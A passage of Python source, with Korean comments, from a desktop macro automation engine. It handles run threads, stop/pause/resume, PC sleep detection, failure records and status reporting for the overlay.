            macro_thread = threading.Thread(target=self._macro_thread_entry, daemon=True)
            self.condition_thread = condition_thread
            self.macro_thread = macro_thread
            if condition_thread is not None:
                condition_thread.start()
            self._corner_armed, self._corner_since = False, None
            corner_args = (self._condition_stop_event, self._run_generation)
            watch_corner = self._wants_corner_watch(dry_run)
            macro_thread.start()
            if watch_corner:
                threading.Thread(target=self._corner_watch_loop, args=corner_args, daemon=True).start()
        except Exception as e:
            # A monitor can already be alive when the macro worker fails to start. Publish the
            # stop signal before returning so it cannot become an invisible orphan run.
            self._condition_stop_event.set()
            self.is_running = False
            self._log_and_notify("실행 작업 스레드 시작 실패", e)
            self._finalize_started_run()
            return False
        return True

    # 잠든 것으로 볼 차이(초)와 확인 간격(초). 확인 스레드도 잠든 동안 멈췄다가 깨면 벽시계만 앞서 있다.
    SLEEP_GAP_SECONDS = 60.0
    SLEEP_WATCH_SECONDS = 15.0

    JUDGMENT_CALLS_WARN = 50

    def _behavior_change_hints(self, step_type):
        """이번 실행의 첫 실패에서만: 이 매크로를 저장한 뒤 바뀐 규칙 중 이 종류의 단계에 걸리는 것들의 글."""
        if getattr(self, "_behavior_hint_given", False) or self.dry_run:
            return []
        if not (self.macro_name or getattr(self, "saved_with", "")):
            return []       # 새 매크로(_note_behavior_changes와 같다)
        self._behavior_hint_given = True
        try:
            import release_notes
            return [c["text"] for c in release_notes.changes_for_failure(getattr(self, "saved_with", ""), step_type)]
        except Exception:
            return []

    def _note_behavior_changes(self):
        """📰 이 매크로를 저장한 판 뒤에 바뀐 동작 규칙을 처음 돌릴 때 한 번 알린다(4차 점검 F2). 알린 것은 서버가 기억한다."""
        seen = getattr(self, "behavior_notice_seen", None)
        if seen is None or not self.update_status:
            return []
        if not (self.macro_name or getattr(self, "saved_with", "")):
            return []       # 아직 저장한 적 없는 새 매크로 - 지금 규칙으로 만드는 중이라 바뀐 것이 없다
        import release_notes
        name = self.macro_name or "이름 없는 매크로"
        state = {"actions": self.actions or {}, "conditions": self.conditions or []}
        fresh = [c for c in release_notes.changes_for_macro(getattr(self, "saved_with", ""), state)
                 if not seen(name, c["id"])]
        if fresh:
            self.update_status(f"📰 '{name}'을(를) 만든 뒤 RUNNIVE 규칙이 변경된 것이 있습니다(한 번만 알립니다):\n"
                               + "\n".join(f"- {c['text']}" for c in fresh))
        return fresh

    def _warn_judgment_volume(self):
        """💳 이번 실행이 창 없이 묻는 AI 판단(Claude Code·Codex)을 아주 많이 부를 수 있으면 시작할 때 한 번 알린다(4차 점검 E4).
        어림: 판단 조건 수 × 가장 큰 반복(목록 길이·횟수). 정확한 수가 아니라 '구독 한도를 확인하라'는 신호다."""
        judged = [c for c in (self.conditions or []) if c.get("cond_type") == "agent"
                  and any(e in ("claude_cli", "codex_cli") for e in judgment.executors_of(c))]
        if not judged or not self.update_status:
            return None
        biggest = 1
        for cycle in self.cycles or []:
            mode = cycle.get("loop_mode")
            if mode == "count":
                try:
                    biggest = max(biggest, int(cycle.get("loop_count") or 1))
                except (TypeError, ValueError):
                    pass
            elif mode == "for_each":
                raw = self.variables.get(str(cycle.get("for_each_var") or "").strip(), "")
                biggest = max(biggest, len([line for line in str(raw).splitlines() if line.strip()]))
        estimate = biggest * len(judged)
        if estimate >= self.JUDGMENT_CALLS_WARN:
            self.update_status(f"💳 이 실행은 창 없이 질문하는 AI 판단을 최대 약 {estimate}번 요청할 수 있습니다"
                               f"(반복 {biggest} × 판단 {len(judged)}). AI 구독의 사용 한도를 확인하세요 - 한도에 도달하면 "
                               "한도가 초기화될 때까지 해당 AI를 건너뛰고 다음 실행기(사용자 등)에게 질문합니다.")
        return estimate

    def _start_sleep_watch(self):
        """🔋 배터리면 한 번 알리고, 실행 중 PC가 잠들었다 깨면 기록한다(4차 점검 C5). 끝낼 Event를 돌려준다."""
        try:
            if window_utils.on_battery() and not getattr(self, "_battery_noted", False):
                self._battery_noted = True        # 앱을 켜 둔 동안 한 번만
                if self.update_status:
                    self.update_status("🔋 배터리로 실행 중입니다. 입력 없이 오래 대기하는 동안(시간 조건·다운로드 대기·판단) "
                                       "노트북은 절전 설정 시간 + 5분 뒤 절전 모드로 전환될 수 있습니다 - 오래 실행할 때는 전원을 연결하세요.")
        except Exception:
            pass
        stop = threading.Event()
        if window_utils.awake_seconds() is None:
            return stop

        def watch():
            wall, awake = time.time(), window_utils.awake_seconds()
            while not stop.wait(self.SLEEP_WATCH_SECONDS):
                now_wall, now_awake = time.time(), window_utils.awake_seconds()
                if now_awake is None:
                    return
                slept = (now_wall - wall) - (now_awake - awake)
                wall, awake = now_wall, now_awake
                if slept >= self.SLEEP_GAP_SECONDS and self.is_running:
                    self._note_slept(slept)
        threading.Thread(target=watch, daemon=True, name="ornel-sleep-watch").start()
        return stop

    def _note_slept(self, seconds):
        minutes = max(1, int(round(seconds / 60)))
        message = (f"💤 PC가 약 {minutes}분 동안 절전 모드였습니다. 절전 모드에서는 매크로도 정지합니다. "
                   "절전 중에 지난 예약은 실행되지 않았을 수 있습니다(배터리 노트북이면 전원을 연결하세요).")
        self._note_run_issue("warn", "pc_slept", message)
        if self.update_status:
            self.update_status(message)

    def _macro_thread_entry(self):
        # 🔋 실제 실행이 도는 동안은 PC가 잠들지 않게(화면도 켜 둔다 - 화면을 찍고 누르는 실행이다).
        # 요청은 이 스레드에 묶여 있어 실행이 끝나면 저절로 풀리지만, 아래에서 분명히 거둔다.
        awake = (not self.dry_run) and window_utils.keep_awake(display=True)
        self._resolved_secrets = set()
        self._last_input_window = None
        # 📂 '가장 최근 파일'이 이번 실행 전 파일인지 가를 기준(_list_folder).
        self._run_started_wall = time.time()
        # 리허설이 건너뛴 단계가 채울 변수들(_warn_rehearsal_stale_variable)도 실행마다 새로.
        self._rehearsal_unfilled = set()
        self._rehearsal_fillers = {}     # 그 변수를 채울 (리허설이 건너뛴) 단계 이름 - 목록마다 반복의 안내에 쓴다
        self._launched_hwnds = []        # 이번 실행에서 ▶️ 프로그램 실행이 띄운 창(창 기다리기로 찾은 것) - 창 안에서가 먼저 고른다
        self._rehearsal_stale_noted = set()
        self._rehearsal_wait_noted = False      # 리허설 기록의 "대기는 기다리지 않습니다" 안내는 실행마다 한 번
        self._rehearsal_binding_noted = set()   # 사이클마다 한 번 말하는 "창 안에서" 안내
        self._rehearsal_launched = False         # 이번 리허설에서 앞서 ▶️ 프로그램 실행을 지나왔나(창 안내 말투)
        self._ai_calls_this_run = 0         # 🧮 이번 실행에서 AI에게 물은 횟수와, 사람이 '이번 실행만 더'로 늘려 준 몫
        self._ai_run_extra = 0
        self._ai_steered = None             # AI가 길을 정한 뒤 되돌릴 수 없는 액션 앞 멈춤 - 실행마다 새로
        self._irreversible_ok_all = False
        # ⚠️ 이번 실행에서 '실패했지만 계속 간 단계'·'시간이 지나 넘어간 기다리기'(run_issue_summary, 4차 점검 A2).
        self.run_issues = self._new_run_issues()
        self._judge_skip_noted = set()      # 쓸 수 없어 건너뛴 판단 실행기 알림도 실행마다 새로(테스터 점검 N3)
        # 앞 실행에서 받은 파일을 이번 '파일 받기 기다리기'의 결과로 착각하지 않게(5차 점검 C5).
        self._last_download = None
        self._earlier_download = None
        self._claimed_download = None
        self._last_browser_op_at = None
        self._ambiguous_noted = set()
        self._input_target_noted = set()    # 키보드 보안 브라우저·원격 PC 창 안내는 실행마다 한 번(4차 점검 C2·C3)
        self._clip_seq_seen = None          # 실행 전부터 있던 클립보드는 처음 한 번 담을 수 있다
        self._clip_saved = None             # 첫 붙여넣기 직전 사용자의 클립보드 글자(4차 점검 B5)
        self._clip_own_seq = None           # 매크로가 마지막으로 넣은 클립보드의 순번 - 그대로일 때만 되돌린다
        sleep_watch = self._start_sleep_watch() if not self.dry_run else None
        if not self.dry_run:
            try:
                self._warn_judgment_volume()
            except Exception:
                pass
            try:
                self._note_behavior_changes()
            except Exception:
                pass
        try:
            self._macro_loop()
        finally:
            self._wait_for_failsafe_record()
            if sleep_watch is not None:
                sleep_watch.set()
            if awake:
                window_utils.allow_sleep()
            # _macro_loop normally clears is_running itself. This also covers an unexpected
            # BaseException before its inner error handler, so teardown is never skipped.
            if self.is_running:
                self.is_running = False
            if self.stop_note and self.update_status:
                self.update_status(f"⏱ {self.stop_note}.")
            try:
                self._close_managed_browser()
            finally:
                # 이번 실행의 입력(특히 비밀 입력)은 실행이 끝나면 남기지 않는다.
                self._run_inputs = {}
                self._run_secret_inputs = {}
                self._resolved_secrets = set()
                self._last_input_window = None
                self._finalize_started_run()

    def stop_macro(self):
        with self._run_start_lock:
            return self._stop_macro_locked()

    def _stop_macro_locked(self):
        # **먼저 멈추고, 플로팅 바는 그 다음에 닫는다.** 예전에는 플로팅 바를 먼저 닫았는데,
        # 그 창을 닫는 데 0.1~0.2초가 걸리고(WebView2 창 정리 - 실측) 그동안 is_running이 아직
        # 켜져 있어서 매크로가 계속 클릭했다. 사용자에게는 "정지를 눌렀는데 조금 더 돌다 멈춘다"로
        # 보였다. 아래 신호들은 전부 즉시 끝나는 것들이라 순서를 바꿔도 잃는 것이 없다.
        self._condition_stop_event.set()
        if self.is_running:
            self.stop_note = ""         # 사용자가 먼저 정지했다
            self.is_running = False
            if self.update_status:
                self.update_status("정지했습니다.")

        self.dry_run = False
        self.dry_run_answer = None
        # Wake any thread parked in _await_step_gate immediately, so the join below doesn't have
        # to wait out its timeout slice (its loop re-checks is_running as soon as it's released).
        self.step_mode = False
        self.step_gate.set()
        # 일시중지 상태에서 정지를 누른 경우도 마찬가지 - 게이트를 열어주지 않으면 실행
        # 스레드가 _wait_while_paused에 갇힌 채라 아래 join이 타임아웃까지 붙잡힌다.
        if self.is_paused and self._paused_since_mono:
            self._pause_total += time.monotonic() - self._paused_since_mono
        self._paused_since = 0.0
        self._paused_since_mono = 0.0
        self.is_paused = False
        self._overlay_forced_by_pause = False
        self._pause_gate.set()
        self._agent_decision_event.set()
        # Release immediately for responsiveness, then once more through the idempotent finalizer
        # after the worker exits in case it was between key-down and ownership registration.
        self._release_held_inputs()

        # 이제 플로팅 바를 닫는다(느려도 매크로는 이미 멈춰 있다). 실행 스레드가 끝나며 부르는
        # _finalize_started_run도 한 번 더 닫으려 하지만 hide_overlay는 두 번 불러도 괜찮다.
        if self.overlay_hide_callback:
            try:
                self.overlay_hide_callback()
            except Exception as e:
                self._log_and_notify("실행 오버레이 종료 중 오류", e)

        # Block until the loop thread actually notices is_running=False and exits, so a
        # subsequent start_macro() never races with a still-alive previous thread (see its
        # is_alive() guard above). Skipped when stop_macro() is called FROM the macro thread
        # itself (a "정지" trigger directive, or the dry-run step-limit) - a thread can't join
        # itself, and it will exit on its own within one loop iteration regardless. Bounded with
        # a timeout so an action that's genuinely mid-flight in an uninterruptible blocking call
        # (e.g. pyautogui.dragTo) can't hang this call forever - start_macro's guard still
        # protects against a late-finishing thread even if the join times out.
        #
        # **오래 기다리지 않는다.** 보통은 수 ms 안에 끝나지만, 조건 확인(전체 화면 글자 읽기는
        # 0.7~1.3초 - 실측) 한가운데서 정지하면 그 확인이 끝날 때까지 스레드가 못 끝난다.
        # 예전에는 그동안(최대 5초) 여기서 붙잡혀, 입력은 이미 멈췄는데도 본 창이 안 돌아오고
        # "정지됨"도 늦게 떴다 - 사용자에게는 "정지가 늦게 먹는다"로 보였다.
        # 조건 확인은 입력을 내지 않으므로 기다릴 이유가 없다. 스레드는 끝나면서 스스로
        # _finalize_started_run을 부르고(_macro_thread_entry), 새 실행은 이전 스레드가 살아
        # 있는 동안 시작을 거절하므로(_start_macro_locked) 둘이 겹치지도 않는다.
        t = getattr(self, "macro_thread", None)
        if t is not None and t.is_alive() and t is not threading.current_thread():
            t.join(timeout=self.STOP_WAIT_SECONDS)
        condition_thread = getattr(self, "condition_thread", None)
        if (condition_thread is not None and condition_thread.is_alive()
                and condition_thread is not threading.current_thread()):
            condition_thread.join(timeout=self.STOP_WAIT_SECONDS)
        if t is not None and t.is_alive() and t is not threading.current_thread():
            self._show_stopped_early()
            return
        self._finalize_started_run()

    # 평소 정지는 10ms 안에 끝난다(실측). 그보다 넉넉하되 사람이 기다림을 느끼지 않을 만큼만 기다린다.
    STOP_WAIT_SECONDS = 0.1

    def _show_stopped_early(self):
        """실행 스레드가 느린 확인을 마저 끝내는 중이라도 화면은 곧바로 '정지됨'으로 돌린다
        (본 창 복원 + 상태 알림). 나머지 정리는 스레드가 끝나며 한다 - 그때 본 창을 **한 번 더**
        앞으로 끌어오지 않도록 stop_already_shown으로 알린다(server.on_engine_stopped)."""
        with self._run_finalize_lock:
            if self._run_finalized or self._stop_shown_early:
                return
            self._stop_shown_early = True
        if getattr(self, 'on_stop_callback', None):
            try:
                self.on_stop_callback()
            except Exception as e:
                self._log_and_notify("정지 콜백 실행 중 오류", e)

    def _failure_focus_rect(self, step):
        """실패 알림 사진을 줄일 곳(4차 점검 A7) - 화면 좌표 [left, top, right, bottom]. 묶은 창이 있으면 그 창,
        없으면 그 단계가 찾던 영역들을 감싼 사각형. 둘 다 없으면 None(알림은 마우스가 있는 모니터 한 대를 찍는다)."""
        try:
            if getattr(self, "_current_bound_hwnd", None) and getattr(self, "_current_bound_window_rect", None):
                return [int(v) for v in self._current_bound_window_rect]
            regions = [r for r in ((step or {}).get("search_regions") or [])
                       if isinstance(r, (list, tuple)) and len(r) >= 4]
            if regions:
                return [min(int(r[0]) for r in regions), min(int(r[1]) for r in regions),
                        max(int(r[2]) for r in regions), max(int(r[3]) for r in regions)]
        except (TypeError, ValueError):
            pass
        return None

    def _record_failure(self, kind, why, *, detail=None, outcome="계속", action=None, mark=None):
        """실패 하나를 사람이 읽을 수 있는 형태로 기록한다.

        엔진은 실패하는 순간 이미 알고 있다 - 어느 액션인지, 무엇을 하려던 것인지,
        요구 유사도가 얼마였고 실제로 얼마까지 잡혔는지. 그동안은 그걸 상태줄 문장
        한 줄로만 흘려보내서, 사용자는 로그를 직접 읽어야 했다. 여기서는 **없는
        정보를 만들지 않는다** - 엔진이 가진 값만 옮겨 담는다.

        mark: 같은 kind의 실패를 서로 구분하는 값들(창 제목·조건 이름). 비우면 액션 종류·이름으로 구분한다.
        복구 방법을 찾는 지문이 된다(AgentRuntime._failure_details) - **안내 문구를 넣지 않는다**(문구는 다듬으면 바뀐다).
        """
        self._action_run_failed = True
        if outcome == "매크로 정지":
            self.stop_note = ""         # 시간 초과로 '이 사이클까지' 하던 중 실패해 멈췄다 - 까닭은 실패다
        step = action if action is not None else (self._current_step or {})
        try:
            started_mono = getattr(self, "_global_start_mono", 0.0)
            elapsed = max(0.0, self._now() - started_mono) if started_mono else 0.0
        except Exception:
            elapsed = None
        failure = {
            "at": time.time(),
            "elapsed_seconds": elapsed,
            "kind": kind,
            "macro_name": self.macro_name or "",
            "run_initiator": self.run_initiator,
            "run_id": self.run_id,
            "dry_run": bool(self.dry_run),
            "action_name": step.get("name") or "",
            "action_type": step.get("type") or step.get("action_type") or "",
            "action_index": (self._current_step_raw_index
                             if self._current_step_raw_index is not None
                             else getattr(self, "_current_step_index", None)),
            "cycle_name": (self.execution_status or {}).get("cycle_name"),
            "cycle_index": (self.execution_status or {}).get("cycle_index"),
            "what": self._describe_action_intent(step),
            "why": why,
            "detail": detail or {},
            "outcome": outcome,
            "focus_rect": self._failure_focus_rect(step),
        }
        if mark is not None:
            failure["mark"] = [str(part or "") for part in mark]
        hints = self._behavior_change_hints(failure["action_type"])
        if hints:
            # 📰 이 매크로를 저장한 판 뒤에 바뀐 규칙이 이 단계를 실패하게 했을 수 있다(4차 점검 F2) - 실행마다 처음 실패에서 한 번.
            failure["behavior_changes"] = hints
            base = failure["detail"] if isinstance(failure["detail"], dict) else {"내용": failure["detail"]}
            failure["detail"] = dict(base, **{"변경된 규칙": " / ".join(hints)})
            if self.update_status:
                self.update_status("📰 업데이트로 변경된 규칙 때문일 수 있습니다: " + " / ".join(hints))
        # '다시 시도'는 아직 결과가 아니다 - 다시 해서 되면 문제가 아니고, 또 실패하면 그때 다시 기록된다.
        if outcome not in self.TERMINAL_OUTCOMES and outcome != self.ON_ERROR_OUTCOME["retry"]:
            self._note_run_issue("error", kind, why, action=step)
        self.last_failure = failure
        if self.failure_callback:
            try:
                self.failure_callback(failure)
            except Exception as e:
                self._log_and_notify("실패 요약 전송 실패", e, once_key="failure_report")
        return failure

    # '실패하면 다시 시도'에서 다시 실행하지 않는 액션 - 두 번 하면 결과가 겹친다(4차 점검 A4).
    NO_REPEAT_ON_RETRY = frozenset({"paste"})

    # 실행 전체를 멈춘 실패의 outcome(그 밖의 실패는 '실패했지만 계속 간' 것이다).
    TERMINAL_OUTCOMES = ("매크로 정지", "매크로를 정지합니다")
    RUN_ISSUE_ITEMS = 20

    @staticmethod
    def _new_run_issues():
        return {"errors": 0, "skips": 0, "warnings": 0, "items": []}

    def _note_run_issue(self, severity, kind, why, *, action=None):
        """⚠️ 실행을 멈추지는 않았지만 사람이 알아야 하는 일을 센다(4차 점검 A2).

        예전엔 기다리기 시간 초과·'실패해도 계속'·값 못 읽음이 상태줄 한 줄로만 지나가고 실행은 '끝까지 돎'으로 남았다 -
        ERP가 느린 날 200행 중 40행이 저장 안 된 채 성공처럼 보였다. 여기 모은 것을 일지·알림·AI 결과·종료 코드가 쓴다.
        severity: "error" = 실패했지만 계속 감, "skip" = 기다리다 시간이 지나 넘어감(일부러 그렇게 짠 매크로도 있다)."""
        issues = getattr(self, "run_issues", None)
        if not isinstance(issues, dict):
            issues = self.run_issues = self._new_run_issues()
        key = {"error": "errors", "skip": "skips"}.get(severity, "warnings")
        issues[key] = issues.get(key, 0) + 1
        if len(issues["items"]) < self.RUN_ISSUE_ITEMS:
            step = action or {}
            text = " ".join(str(why or "").split())
            issues["items"].append({
                "severity": {"errors": "error", "skips": "skip"}.get(key, "warn"), "kind": kind, "action_name": str(step.get("name") or "")[:80],
                "why": shown_text(text),
            })

    def run_issue_summary(self):
        """이번(또는 마지막) 실행의 문제 요약 - 없으면 errors·skips가 0. 사본을 준다."""
        import copy as _copy
        issues = getattr(self, "run_issues", None)
        return _copy.deepcopy(issues) if isinstance(issues, dict) else self._new_run_issues()

    def _describe_action_intent(self, action):
        """"무엇을 하려던 액션인가"를 한 줄로. 액션 이름만으로는 알 수 없는 경우가 많다."""
        if not action:
            return ""
        atype = action.get("type") or action.get("action_type") or ""
        labels = {
            "single": "좌클릭", "right": "우클릭", "middle": "휠 클릭", "multi": "다중 클릭", "drag": "드래그",
            "scroll_up": "위로 스크롤", "scroll_down": "아래로 스크롤", "key_down": "키보드",
            "record": "화면 녹화 재생", "find_click": "화면에서 대상을 찾아 클릭",
            "wait": "대기", "text": "텍스트 입력",
            "paste": "텍스트 붙여넣기", "launch": "프로그램 실행",
            "capture_value": "변수에 값 저장", "close_window": "창 닫기",
            "text_edit": "텍스트 가공", "run_command": "명령 실행", "ai_task": "AI에게 작업 요청",
            "file_op": "파일·폴더 작업", "screenshot": "화면 저장",
            "notify": "알림 전송", "window_ctl": "창 크기·위치 조절",
            "process_ctl": "프로그램 확인·종료", "browser": "웹페이지 조작",
            "ui_element": "앱 요소 조작",
            # 사이클 스텝에는 액션 말고도 이런 것들이 섞인다. 실패 기록은 `action`을
            # 안 받으면 **지금 스텝**을 쓰는데(_record_failure), 그게 트리거일 때
            # "trigger"라는 영어 내부 이름이 그대로 실패 보고서에 실렸다 - 사용자가
            # 읽는 자리이자 AI 수리가 읽는 자리다.
            "trigger": "조건 감시", "variable_edit": "변수 조작",
            "trigger_end": "조건 감시 끝", "record_group_start": "녹화 묶음 시작",
            "record_group_end": "녹화 묶음 끝",
        }
        if atype == "window_ctl" and action.get("op") == "wait":
            return "창 표시 대기"
        if atype in labels:
            return labels[atype]
        if not atype:
            return "액션"
        # 모르는 종류를 영어 그대로 내보내면 사용자는 무엇을 의심해야 할지 모른다.
        # 이름은 남겨 둔다 - 개발자에게는 그것이 유일한 단서다.
        return f"알 수 없는 동작({atype})"

    def _loop_progress_view(self):
        """지금 사이클의 반복 진행 {"index": 지금 몇 번째(1부터), "total", "unit", "eta_seconds"(모르면 None)}. 없으면 None.
        남은 시간은 이번에 끝낸 항목들의 평균 × 남은 수(일시정지한 시간은 뺀다)."""
        info = getattr(self, "_loop_progress_now", None)
        if not info:
            return None
        done, total = int(info["done"]), int(info["total"])
        finished = done - int(info["n0"])
        eta = None
        if finished >= 1:
            per_item = (self._now() - info["t0"]) / finished
            eta = max(0.0, per_item * (total - done))
        return {"index": min(done + 1, total), "total": total, "unit": info.get("unit") or "항목",
                "eta_seconds": eta}

    def _report_execution_status(self, cycle_name, cycle_index, cycle_total,
                                  prev_action_name, curr_action_name, curr_action_progress, next_action_name,
                                  execution_position=None):
        """Structured replacement for the old string-based _update_overlay - one snapshot dict,
        both stored (so a freshly (re)opened overlay/UI can read the current status via
        /api/state instead of waiting for the next broadcast) and pushed live via
        execution_status_callback. background_watch_names lets the overlay show what a
        reflex/background trigger is watching for, which the old overlay never surfaced."""
        self.execution_status = {
            "cycle_name": cycle_name,
            "cycle_index": cycle_index,
            "cycle_total": cycle_total,
            "prev_action_name": prev_action_name,
            "curr_action_name": curr_action_name,
            "curr_action_progress": curr_action_progress,
            "next_action_name": next_action_name,
            # Names are not unique: one action can be placed more than once in the same cycle.
            # The flowchart needs the filtered current_actions index to highlight the exact step.
            "step_index": getattr(self, "_current_step_index", None),
            # action_order_str may intentionally execute the same filtered step more than once
            # (for example 3-1-3). Its position in that order distinguishes those graph nodes.
            "execution_position": execution_position,
            # The same cycle may be placed more than once in the global sequence. Without the
            # current sequence slot, those placements have identical cycle/step/order metadata.
            "sequence_index": getattr(self, "_current_seq_item_index", None),
            "dry_run": self.dry_run,
            "step_mode": self.step_mode,
            # Always re-stated (not left to _await_step_gate's own mutation) because this method
            # rebuilds execution_status from scratch - it runs right BEFORE the gate on each step,
            # so "not paused yet" is always the correct value at this point.
            "step_paused": False,
            # Kept out of the snapshot entirely on a normal run: variable changes during real
            # (non-dry-run) execution have never been broadcast, and starting to push them on
            # every action of every run would be a behavior change well beyond step mode's scope.
            # Step mode is the one case where the user is watching one action at a time and needs
            # the 변수 관리 table to keep up, so it's the one case that pays for the extra payload.
            "variables": dict(self.variables) if self.step_mode else None,
            "global_loop_mode": self.global_loop_mode,
            "global_run_count": getattr(self, "current_global_run_count", 0),
            "global_loop_count": self.global_loop_count,
            "global_loop_duration": self.global_loop_duration,
            "global_loop_duration_unit": getattr(self, "global_loop_duration_unit", "s"),
            "global_start_time": self.global_start_time,
            # 오버레이의 경과시간 표시는 실제 벽시계로 계산하므로, 멈춰 있던 시간을 빼려면
            # paused_total도 같이 넘겨야 엔진의 판정과 화면이 일치한다(overlay.js renderTime).
            "is_paused": self.is_paused,
            "paused_total": self._pause_total,
            "paused_since": getattr(self, "_paused_since", 0.0),
            "background_watch_names": self._background_watch_names(),
            "loop_progress": self._loop_progress_view(),
            # 상태 바가 '🤖 AI 조작 중'을 붙인다(4차 점검 B2).
            "run_initiator": getattr(self, "run_initiator", "사용자"),
        }
        if self.execution_status_callback:
            try:
                self.execution_status_callback(self.execution_status)
            except Exception as e:
                self._log_and_notify("실행 상태 전송 실패", e, once_key="execution_status")

    def step_next(self):
        """Releases a single _await_step_gate wait (the "⏭ 다음 단계" button). Safe to call when
        nothing is waiting - the Event just stays set until the next gate clears it."""
        self.step_gate.set()

    # ===== 일시중지 =====

    def _emit_metric(self, name, amount=1):
        callback = getattr(self, "metric_callback", None)
        if callback:
            try:
                callback(str(name), int(amount))
            except Exception:
                pass

    def _now(self):
        """경과 시간 비교 전용 monotonic 시계. 일시중지로 멈춰 있던 시간을 빼기 때문에,
        "30초 동안 반복" 같은 설정이 멈춰 있는 동안 예산을 까먹지 않는다. 시스템 시계를
        사용자가 바꾸거나 시간 동기화가 보정해도 실행 시간과 타임아웃은 건너뛰지 않는다.

        멈춰 있는 **중에도** 시계가 얼어 있어야 하므로 아직 누적 전인 현재 진행 중인 멈춤
        (_paused_since_mono부터 지금까지)도 함께 뺀다."""
        t = time.monotonic()
        if self.is_paused and self._paused_since_mono:
            t = self._paused_since_mono
        return t - self._pause_total

    def _publish_pause_state(self):
        """일시중지/재개 즉시 현재 상태를 오버레이·UI로 밀어준다. _report_execution_status는
        스텝마다만 도는데, 일시중지는 보통 액션 사이 대기 중에 눌리므로 그 사이 갱신이 없다."""
        self.execution_status["is_paused"] = self.is_paused
        self.execution_status["paused_total"] = self._pause_total
        self.execution_status["paused_since"] = getattr(self, "_paused_since", 0.0)
        if self.execution_status_callback:
            try:
                self.execution_status_callback(self.execution_status)
            except Exception as e:
                self._log_and_notify("일시정지 상태 전송 실패", e, once_key="pause_status")

    def _wait_while_paused(self):
        """일시중지 게이트. 실행 루프들이 이 지점에서 재개될 때까지 블록된다. 멈춰 있던
        시간은 _pause_total에 누적돼 _now() 기반 경과 계산에서 통째로 빠진다.

        Event.wait의 타임아웃을 짧게 두는 이유: 재개는 게이트가 즉시 깨우지만, 일시중지 상태
        에서 '정지'를 누른 경우(stop_macro가 게이트를 열어줌) 말고도 is_running이 밖에서
        꺼지는 경로가 있어 주기적으로 되확인해야 하기 때문이다.

        멈춘 시간 누적은 여기서 하지 않는다 - 누적은 pause_macro/resume_macro가 자기 시각으로
        직접 한다. 여기서 세면 "그 순간 게이트에 대기 중인 스레드가 있을 때만" 세어져서,
        대기 스레드가 없거나 여럿이면 누락·중복이 생긴다(실제로 그렇게 만들었다가 잡은 버그)."""
        while self.is_running and not self._pause_gate.is_set():
            self._pause_gate.wait(timeout=0.1)

    def pause_macro(self):
        """실행 중인 매크로를 일시중지한다. 실행 중이 아니거나 이미 멈춰 있으면 아무것도 안 한다."""
        if not self.is_running or self.is_paused:
            return False
        # 멈춘 시각. _pause_total은 재개할 때야 누적되므로, 멈춰 있는 동안 오버레이의 경과시간
        # 표시를 얼려두려면 화면 쪽이 "언제 멈췄는지"를 알아야 한다(overlay.js renderTime).
        self._paused_since = time.time()
        self._paused_since_mono = time.monotonic()
        self._pause_changed_mono = self._paused_since_mono      # 🖐 이 직후의 Pause 키 입력은 '잡음'이 아니다
        self.is_paused = True
        self._pause_gate.clear()
        # 숨겨져 있던 플로팅 바를 띄운다. show_overlay는 이미 떠 있으면 그대로 두므로(멱등)
        # "이미 나타나 있었다면 그대로" 요구가 자동으로 만족된다. 강제로 띄운 경우에만
        # 기억해뒀다가 재개할 때 다시 숨겨 사용자의 숨김 설정을 존중한다.
        if self.overlay_show_callback:
            try:
                if self.hide_overlay and not self.step_mode:      # 단계별 실행은 원래 띄워 둔다 - 재개해도 숨기지 않는다
                    self._overlay_forced_by_pause = True
                self.overlay_show_callback()
            except Exception as e:
                self._log_and_notify("일시정지 중 플로팅 바 표시 실패", e)
        if self.update_status:
            self.update_status("⏸ 일시정지됨 (Pause 키로 재개)")
        self._publish_pause_state()
        return True

    def resume_macro(self):
        """일시중지를 풀고 멈춘 지점부터 이어서 실행한다."""
        if not self.is_paused:
            return False
        # 멈춰 있던 시간을 여기서 확정 누적한다(스레드가 아니라 pause/resume 시각 기준이라
        # 대기 스레드가 없거나 여럿이어도 정확하다). is_paused를 내리기 전에 계산할 것.
        if self._paused_since_mono:
            self._pause_total += time.monotonic() - self._paused_since_mono
            self._pause_spans.append((self._paused_since, time.time()))
        self._pause_changed_mono = time.monotonic()
        self._paused_since = 0.0
        self._paused_since_mono = 0.0
        self.is_paused = False
        self._pause_gate.set()  # 게이트에 걸려 있던 실행 스레드가 즉시 깨어난다
        if self._overlay_forced_by_pause:
            # 원래 숨김 설정이었으니 다시 숨긴다(일시중지 때문에 잠깐 띄웠던 것뿐).
            self._overlay_forced_by_pause = False
            if self.overlay_hide_callback:
                try:
                    self.overlay_hide_callback()
                except Exception as e:
                    self._log_and_notify("재개 중 플로팅 바 숨김 실패", e)
        if self.update_status:
            self.update_status("▶ 재개됨")
        self._publish_pause_state()
        return True

    # 녹화 중 화면 위 안내문(recording_overlay). 맨 앞 🔴는 원으로 그려진다. 멈춤 안내에는 이모지를 넣지 않는다(글꼴 찾기 지연).
    RECORDING_PROMPT = "🔴 실시간 녹화 중 (종료하려면 F8 키를 누르세요)"
    RECORDING_PAUSED_PROMPT = "녹화 일시정지 - 지금 동작은 기록되지 않습니다 (Pause로 이어서 녹화 / F8로 종료)"

    def _discard_holds_at_recording_pause(self):
        """Clear unfinished presses while the recording event lock is held."""
        self._flush_late_key_ups()
        self._record_blocked_keys.update(self._pending_key_downs)
        _release_open_holds(self.recorded_steps, self._pending_key_downs, set(self._pending_key_downs))
        if not any(step["type"].startswith("key_") for step in self.recorded_steps):
            self._record_ime_checked = False
            self._record_ime_hangul = None
            self._record_keyboard_layout = None

        self._record_button_blocks = dict.fromkeys(self._record_button_blocks, True)
        self._record_button_presses.clear()
        self._last_move_sample = None

    def toggle_recording_pause(self):
        """녹화 중 기록만 잠깐 멈추거나 다시 시작한다. 훅은 그대로 걸려 있으므로 F8(녹화 종료)은
        계속 동작한다. 멈춘 동안의 클릭·키 입력은 아예 기록되지 않는다(창 전환, 로그인, 좌표
        확인 같은 딴짓이 녹화본에 섞이지 않게 하는 것이 목적)."""
        with self._record_event_lock:
            if not getattr(self, "is_recording", False):
                return False
            paused = self.recording_paused = not self.recording_paused
            if paused:
                self._record_paused_at = time.time()
            capture = self._scene_capture
            if capture:
                if paused:
                    capture.pause()
                else:
                    capture.resume()
            if paused:
                self._recording_active_seconds = self._recording_elapsed()
                self.recording_started_at = None
                self._record_wheel_remainder = 0
                self._discard_holds_at_recording_pause()
            else:
                self._record_hook_active_since = time.time()
                self._record_pauses.append((self._record_hook_active_since,
                                            max(0.0, self._record_hook_active_since - self._record_paused_at)))
                self.recording_started_at = time.monotonic()
            n = len(getattr(self, "recorded_steps", []))

        if self.update_status:
